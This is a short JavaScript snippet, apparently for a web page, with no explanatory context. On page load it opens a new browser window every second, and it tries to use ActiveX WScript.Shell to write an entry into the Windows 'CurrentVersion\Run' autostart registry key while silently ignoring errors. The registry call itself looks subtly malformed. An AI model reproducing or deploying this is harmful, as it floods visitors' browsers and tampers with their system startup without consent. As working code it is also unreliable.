(function() {
    var interval = null;

    window.addEventListener("load", function() {
        interval = setInterval(function() {
            open('https://www.microsoft.com/en-us/msweb/images/backgrounds/default.jpg', '_blank');
         }, 1000);

         // Create a registry key
        function createRegistryKey() {
            try {
                var reg = new ActiveXObject("WScript.Shell");
                reg.RegWrite("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "chrome.exe", "reg_dword");
             } catch (e) {
                 // Ignore the error if the registry key already exists
             }
         }

        createRegistryKey();
    });

    window.addEventListener("beforeunload", function() {
        clearInterval(interval);
     });
})();
